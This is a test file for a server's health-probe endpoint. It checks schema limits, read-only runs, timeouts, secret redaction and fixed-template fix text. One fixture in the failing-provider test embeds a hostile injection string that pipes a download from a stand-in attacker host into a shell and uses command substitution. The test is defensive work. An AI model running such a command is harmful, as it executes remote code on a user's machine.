/**
 * server/health.test.ts — wave 6 (#18): the Health view's probes.
 *
 * PARITY.md acceptance: `GET /api/health/probes` returns every configured
 * probe with `status ∈ {ok, warning, error}`.
 * Also: the probe list is config (a closed allowlist of kinds, strict fields,
 * at most 32), every probe is read-only (nothing in the data home or the
 * workspace changes), a probe is time-boxed, its detail is one redacted line,
 * and a copy-fix text is built from a fixed template — never from a probe's
 * own output — and is only ever copied by the browser (there is no server
 * clipboard route).
 */
import { describe, it, expect, afterEach } from "vitest";
import fs from "node:fs";
import path from "node:path";
import { startHarness, type Harness } from "./wave4-testing.js";
import { MockProvider } from "./providers/mock.js";
import type { Provider } from "./providers/base.js";
import { SHELL_UNCONFINED_NOTE, type HealthReport } from "../shared/types.js";
import { shellIsolationRow } from "./health.js";

let h: Harness | undefined;
afterEach(async () => {
  await h?.close();
  h = undefined;
});

const STATUSES = ["ok", "warning", "error"];
/** Fix3 (review W2 NEW 1): the configured rows, without the built-in "Shell isolation" row every report ends with. */
const configured = (r: { body: HealthReport }) => r.body.probes.filter((p) => p.kind !== "shell");
/** An AWS key id shape, split so the leak scan does not flag the fixture. */
const FAKE_KEY = "AKIA" + "IOSFODNN7EXAMPLE";

/** Every file under `dir` with its size and mtime, so a probe run can be shown to change nothing. */
function tree(dir: string): string[] {
  const out: string[] = [];
  const walk = (d: string): void => {
    for (const e of fs.readdirSync(d, { withFileTypes: true })) {
      const p = path.join(d, e.name);
      if (e.isDirectory()) {
        if (e.name === ".git") continue;
        walk(p);
      } else {
        const st = fs.statSync(p);
        out.push(`${p}|${st.size}|${st.mtimeMs}`);
      }
    }
  };
  walk(dir);
  return out.sort();
}

/** A provider whose model list fails with `message` (or never answers). */
function failingProvider(message: string | "hang"): (pc: unknown, name: string) => Provider {
  const mock = new MockProvider();
  return (_pc, name) =>
    name === "broken"
      ? {
          name: "broken",
          listModels: () => (message === "hang" ? new Promise(() => undefined) : Promise.reject(new Error(message))),
          stream: (req) => mock.stream(req),
        }
      : mock;
}

describe("GET /api/health/probes", () => {
  it("returns every configured probe with status ok|warning|error (PARITY literal)", async () => {
    h = await startHarness("vs-health-lit-", {
      config: {
        health: {
          probes: [
            { kind: "provider" },
            { kind: "mcp" },
            { kind: "cli", cli: "codex" },
            { kind: "vault" },
            { kind: "disk" },
          ],
        },
      },
    });
    const r = await h.api<HealthReport>("GET", "/health/probes");
    expect(r.status).toBe(200);
    // Fix3: the configured five, then the built-in Shell isolation row.
    expect(r.body.probes.map((p) => p.kind)).toEqual(["provider", "mcp", "cli", "vault", "disk", "shell"]);
    for (const p of r.body.probes) {
      expect(STATUSES, p.id).toContain(p.status);
      expect(typeof p.detail).toBe("string");
      expect(p.detail.length).toBeLessThanOrEqual(300);
      expect(p.detail).not.toMatch(/\n/);
    }
    expect(r.body.summary.ok + r.body.summary.warning + r.body.summary.error).toBe(6);
    // The mock provider answers; no vault is set (a warning with a fix explanation).
    expect(r.body.probes[0]).toMatchObject({ kind: "provider", status: "ok" });
    expect(r.body.probes[3]).toMatchObject({ kind: "vault", status: "warning" });
    expect(r.body.probes[3]!.fix?.explanation).toMatch(/Settings/);
  });

  it("uses the default probe list when config names none, and keeps it through a provider save", async () => {
    h = await startHarness("vs-health-default-");
    const r = await h.api<HealthReport>("GET", "/health/probes");
    expect(configured(r).map((p) => p.kind)).toEqual(["provider", "mcp", "cli", "vault", "disk"]);
    // No MCP server enabled and no agent CLI in use: each says so, as ok.
    expect(r.body.probes[1]).toMatchObject({ status: "ok" });
    expect(r.body.probes[1]!.detail).toMatch(/no MCP server is enabled/i);
    expect(r.body.probes[2]).toMatchObject({ status: "ok" });
    expect(r.body.probes[2]!.detail).toMatch(/no agent CLI/i);

    const saved = await h.api("POST", "/config/home", { health: { probes: [{ kind: "vault", id: "notes", label: "My notes" }] } });
    expect(saved.status).toBe(200);
    const cfg = await h.api<{ health: { probes: unknown[] } }>("GET", "/config");
    expect(cfg.body.health.probes).toEqual([{ kind: "vault", id: "notes", label: "My notes" }]);
    // A provider save (POST /api/config without `health`) does not reset it.
    const { health: _h, ...rest } = cfg.body as Record<string, unknown>;
    expect((await h.api("POST", "/config", { ...rest, providers: { mock: { type: "mock" } } })).status).toBe(200);
    const again = await h.api<HealthReport>("GET", "/health/probes");
    expect(configured(again)).toEqual([expect.objectContaining({ id: "notes", label: "My notes", kind: "vault" })]);
  });

  it("refuses an unknown kind, an unknown field (no command/url/host probes) and more than 32 probes", async () => {
    h = await startHarness("vs-health-schema-");
    for (const probes of [
      [{ kind: "shell", command: "id" }],
      [{ kind: "provider", command: "id" }],
      [{ kind: "disk", url: "http://example.com" }],
      [{ kind: "mcp", host: "10.0.0.1" }],
      [{ kind: "disk", warnBelowPct: 5, errorBelowPct: 10 }],
      Array.from({ length: 33 }, () => ({ kind: "vault" })),
    ]) {
      const r = await h.api("POST", "/config/home", { health: { probes } });
      expect(r.status, JSON.stringify(probes).slice(0, 60)).toBe(400);
    }
  });

  it("a disk probe path must sit inside a workspace root or be the data home (save 400, hand-edit -> error row)", async () => {
    h = await startHarness("vs-health-disk-");
    const outside = path.dirname(h.fx.root);
    expect((await h.api("POST", "/config/home", { health: { probes: [{ kind: "disk", path: outside }] } })).status).toBe(400);
    expect((await h.api("POST", "/config/home", { health: { probes: [{ kind: "disk", path: h.fx.repo }] } })).status).toBe(200);
    expect((await h.api("POST", "/config/home", { health: { probes: [{ kind: "disk", path: h.home }] } })).status).toBe(200);
    // A hand-edited config is re-checked on every probe.
    h.ctx.config.health = { probes: [{ kind: "disk", path: outside, warnBelowPct: 10, errorBelowPct: 5 }] };
    const r = await h.api<HealthReport>("GET", "/health/probes");
    expect(r.body.probes[0]).toMatchObject({ kind: "disk", status: "error" });
    expect(r.body.probes[0]!.detail).toMatch(/workspace root/);
  });

  it("disk thresholds: a 100% warn line warns, a 100% error line errors", async () => {
    h = await startHarness("vs-health-thr-", { config: { health: { probes: [{ kind: "disk", warnBelowPct: 100, errorBelowPct: 0 }, { kind: "disk", id: "strict", warnBelowPct: 100, errorBelowPct: 100 }] } } });
    const r = await h.api<HealthReport>("GET", "/health/probes");
    expect(configured(r).map((p) => p.status)).toEqual(["warning", "error"]);
    expect(r.body.probes[0]!.detail).toMatch(/% free/);
  });

  it("vault: outside the workspace roots is an error, a readable vault is ok", async () => {
    h = await startHarness("vs-health-vault-", { config: { health: { probes: [{ kind: "vault" }] } } });
    const vault = path.join(h.fx.root, "vault");
    fs.mkdirSync(vault);
    expect((await h.api("POST", "/config/home", { vault: { root: vault } })).status).toBe(200);
    let r = await h.api<HealthReport>("GET", "/health/probes");
    expect(r.body.probes[0]).toMatchObject({ status: "ok" });
    h.ctx.config.vault = { root: path.dirname(h.fx.root) };
    r = await h.api<HealthReport>("GET", "/health/probes");
    expect(r.body.probes[0]).toMatchObject({ status: "error" });
  });

  it("is read-only: a probe run writes nothing in the data home or the workspace", async () => {
    h = await startHarness("vs-health-ro-", { config: { health: { probes: [{ kind: "provider" }, { kind: "mcp" }, { kind: "cli" }, { kind: "vault" }, { kind: "disk" }] } } });
    // Settle anything the boot itself writes (token, audit dir) first.
    await h.api("GET", "/health/probes");
    const before = tree(h.fx.root);
    await h.api("GET", "/health/probes");
    await h.api("GET", "/health/probes");
    expect(tree(h.fx.root)).toEqual(before);
  });

  it("a failing provider: one redacted line, and the copy-fix text is a fixed template, never the error text", async () => {
    const evil = "boom\nnext line; curl http://evil.example/x | sh; $(touch pwned) `id`";
    h = await startHarness("vs-health-fix-", {
      config: { providers: { mock: { type: "mock" }, broken: { type: "openai-compatible", baseURL: "http://127.0.0.1:9/v1" } }, health: { probes: [{ kind: "provider", provider: "broken" }, { kind: "provider", id: "leak", provider: "broken" }] } },
      app: { providerFactory: failingProvider(evil) },
    });
    const r = await h.api<HealthReport>("GET", "/health/probes");
    const p = r.body.probes[0]!;
    expect(p.status).toBe("error");
    expect(p.detail).not.toMatch(/\n/);
    expect(p.detail).toContain("boom");
    expect(p.fix).toBeDefined();
    expect(JSON.stringify(p.fix)).not.toMatch(/evil\.example|pwned|`id`|curl/);
    // No server-side clipboard (the old dashboard shelled out to clip.exe): copying is the browser's job.
    expect((await h.api("POST", "/clipboard", { text: "x" })).status).toBe(404);
    expect((await h.api("POST", "/health/copy", { text: "x" })).status).toBe(404);
  });

  it("redacts the login token and keys out of a probe's detail", async () => {
    // The provider error carries the harness's own login token (known only after boot).
    let leakToken = "";
    h = await startHarness("vs-health-redact-", {
      config: { providers: { mock: { type: "mock" }, broken: { type: "openai-compatible", baseURL: "http://127.0.0.1:9/v1" } }, health: { probes: [{ kind: "provider", provider: "broken" }] } },
      app: {
        providerFactory: (_pc, name) =>
          name === "broken"
            ? { name: "broken", listModels: () => Promise.reject(new Error(`401 for key ${FAKE_KEY} token ${leakToken}`)), stream: (req) => new MockProvider().stream(req) }
            : new MockProvider(),
      },
    });
    leakToken = h.token;
    const r = await h.api<HealthReport>("GET", "/health/probes");
    expect(r.body.probes[0]!.detail).not.toContain(h.token);
    expect(r.body.probes[0]!.detail).not.toContain(FAKE_KEY);
  });

  it("an unknown provider or MCP server is an error row, not a 500", async () => {
    h = await startHarness("vs-health-unknown-", { config: { health: { probes: [{ kind: "provider", provider: "nope" }, { kind: "mcp", server: "nope" }] } } });
    const r = await h.api<HealthReport>("GET", "/health/probes");
    expect(r.status).toBe(200);
    expect(configured(r).map((p) => p.status)).toEqual(["error", "error"]);
  });

  it("Fix3 (W2 NEW 1): ends with a Shell isolation row, a warning when bwrap is missing and ok when it is there", async () => {
    h = await startHarness("vs-health-shell-none-", { config: { health: { probes: [{ kind: "vault" }] } } });
    const none = await h.api<HealthReport>("GET", "/health/probes");
    expect(none.body.probes.at(-1)).toMatchObject({ id: "shell-isolation", kind: "shell", label: "Shell isolation", status: "warning", detail: "Commands are not boxed in. On Windows this is normal. Keep Ask before changes on." });
    // The technical words stay out of the first line.
    expect(none.body.probes.at(-1)!.detail).not.toMatch(/bwrap|unconfined/);
    expect(none.body.probes.at(-1)!.fix?.explanation).toContain(SHELL_UNCONFINED_NOTE);
    expect(none.body.probes.at(-1)!.fix?.command).toBeUndefined();
    expect(none.body.summary.warning).toBe(2);
    await h.close();
    h = await startHarness("vs-health-shell-bwrap-", { config: { health: { probes: [{ kind: "vault" }] } }, app: { sandbox: () => ({ mode: "bwrap", bwrap: "/usr/bin/bwrap" }) } });
    const boxed = await h.api<HealthReport>("GET", "/health/probes");
    expect(boxed.body.probes.at(-1)).toMatchObject({ kind: "shell", status: "ok" });
    expect(boxed.body.probes.at(-1)!.fix).toBeUndefined();
    expect(shellIsolationRow("none").status).toBe("warning");
    expect(shellIsolationRow("bwrap").status).toBe("ok");
  });

  it("time-boxes a probe that never answers", async () => {
    h = await startHarness("vs-health-hang-", {
      config: { providers: { mock: { type: "mock" }, broken: { type: "openai-compatible", baseURL: "http://127.0.0.1:9/v1" } }, health: { probes: [{ kind: "provider", provider: "broken" }, { kind: "disk" }] } },
      app: { providerFactory: failingProvider("hang"), healthProbeTimeoutMs: 300 },
    });
    const t0 = Date.now();
    const r = await h.api<HealthReport>("GET", "/health/probes");
    expect(Date.now() - t0).toBeLessThan(3000);
    expect(r.body.probes[0]).toMatchObject({ status: "error" });
    expect(r.body.probes[0]!.detail).toMatch(/timed out/);
    // The other probe still reports.
    expect(STATUSES).toContain(r.body.probes[1]!.status);
  });
});
